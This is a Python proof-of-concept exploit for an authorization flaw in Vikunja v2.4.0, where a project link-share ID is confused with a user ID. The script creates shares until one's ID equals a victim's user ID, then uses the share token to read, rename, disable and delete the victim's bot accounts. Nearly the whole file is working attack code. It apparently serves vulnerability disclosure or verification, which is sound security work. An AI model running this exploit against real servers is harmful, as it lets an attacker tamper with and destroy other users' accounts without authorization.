#!/usr/bin/env python3
"""Vikunja v2.4.0: link-share token treated as bot owner (share.ID confused with user.ID).

Run: python3 -I proof.py http://127.0.0.1:3456
"""
import json, random, string, sys, time, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"
SUF = "".join(random.choice(string.ascii_lowercase) for _ in range(6))
PW = "Passw0rd!23x"


def req(method, path, token=None, body=None):
    for _ in range(8):
        st, b = _req(method, path, token, body)
        if st != 429:
            return st, b
        time.sleep(10)
    return st, b


def _req(method, path, token=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(BASE + path, data=data, method=method)
    r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            raw = resp.read()
            return resp.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw.decode(errors="replace")
    except Exception as e:
        fail("request %s %s failed: %s" % (method, path, e))


def fail(msg):
    print("FAIL:", msg)
    sys.exit(1)


def register_and_login(name):
    st, u = req("POST", "/register", body={"username": name, "password": PW, "email": name + "@example.com"})
    if st not in (200, 201):
        fail("register %s: %s %s" % (name, st, u))
    st, t = req("POST", "/login", body={"username": name, "password": PW})
    if st != 200:
        fail("login %s: %s %s" % (name, st, t))
    return u["id"], t["token"]


def new_victim(i):
    vid, vtok = register_and_login("victim%s%d" % (SUF, i))
    st, bot = req("PUT", "/user/bots", vtok, {"username": "bot-v%s%d" % (SUF, i), "name": "Victim bot"})
    if st not in (200, 201):
        fail("victim bot create: %s %s" % (st, bot))
    st, bot2 = req("PUT", "/user/bots", vtok, {"username": "bot-w%s%d" % (SUF, i), "name": "Victim bot 2"})
    if st not in (200, 201):
        fail("victim bot2 create: %s %s" % (st, bot2))
    return vid, vtok, bot, bot2


# Attacker: an ordinary registered user with their own project.
mid, mtok = register_and_login("mallory" + SUF)
st, proj = req("PUT", "/projects", mtok, {"title": "attacker project"})
if st not in (200, 201):
    fail("project create: %s %s" % (st, proj))
pid = proj["id"]

# Victim: another user who owns a bot.
vi = 0
vid, vtok, bot, bot2 = new_victim(vi)
print("victim user id=%d owns bot id=%d (%s)" % (vid, bot["id"], bot["username"]))

# CONTROL: the attacker's own user token cannot see/modify the victim's bot.
st, body = req("GET", "/user/bots/%d" % bot["id"], mtok)
print("control: attacker user GET victim bot ->", st)
if st != 403:
    fail("control did not hold (expected 403, got %s %s)" % (st, body))
st, body = req("POST", "/user/bots/%d" % bot["id"], mtok, {"name": "x", "username": bot["username"]})
print("control: attacker user UPDATE victim bot ->", st)
if st != 403:
    fail("control update did not hold (expected 403, got %s %s)" % (st, body))
st, body = req("GET", "/user/bots", mtok)
if st != 200 or any(b.get("id") == bot["id"] for b in (body or [])):
    fail("control list leaked: %s %s" % (st, body))
print("control: attacker user GET /user/bots ->", st, body)

# Create read-only link shares on the attacker's own project until a share's
# numeric id equals the victim's user id.
share = None
for _ in range(300):
    st, sh = req("PUT", "/projects/%d/shares" % pid, mtok, {"permission": 0})
    if st not in (200, 201):
        fail("share create: %s %s" % (st, sh))
    if sh["id"] == vid:
        share = sh
        break
    if sh["id"] > vid:
        # Victim id already passed; register a fresh victim (next user id).
        vi += 1
        vid, vtok, bot, bot2 = new_victim(vi)
if share is None:
    fail("could not align share id with a victim user id")
print("link share id=%d (read-only, on attacker's own project) == victim user id=%d" % (share["id"], vid))

st, la = req("POST", "/shares/%s/auth" % share["hash"], body={})
if st != 200:
    fail("link share auth: %s %s" % (st, la))
ltok = la["token"]

# GAP 1: list + read the victim's bots.
st, lst = req("GET", "/user/bots", ltok)
print("link share GET /user/bots ->", st, lst)
leak = st == 200 and isinstance(lst, list) and any(b.get("id") == bot["id"] for b in lst)
st, one = req("GET", "/user/bots/%d" % bot["id"], ltok)
print("link share GET /user/bots/%d ->" % bot["id"], st)

# GAP 2: modify (rename + disable) the victim's bot.
st, upd = req("POST", "/user/bots/%d" % bot["id"], ltok,
              {"name": "pwned-by-link-share", "status": 2, "username": bot["username"]})
print("link share UPDATE victim bot ->", st, upd)
st, vlist = req("GET", "/user/bots", vtok)
changed = isinstance(vlist, list) and any(
    b.get("id") == bot["id"] and b.get("name") == "pwned-by-link-share" and b.get("status") == 2 for b in vlist)
print("victim now sees:", vlist)

# GAP 3: delete the victim's second bot user entirely.
st, d = req("DELETE", "/user/bots/%d" % bot2["id"], ltok)
print("link share DELETE victim bot %d ->" % bot2["id"], st, d)
st, vlist2 = req("GET", "/user/bots", vtok)
deleted = (st == 200 and isinstance(vlist2, list) and not any(b.get("id") == bot2["id"] for b in vlist2)
           and any(b.get("id") == bot2["id"] for b in vlist))
print("victim bot list after delete:", vlist2)

if leak and changed and deleted:
    print("PROOF: OK")
    sys.exit(0)
fail("gap not shown (leak=%s changed=%s deleted=%s)" % (leak, changed, deleted))
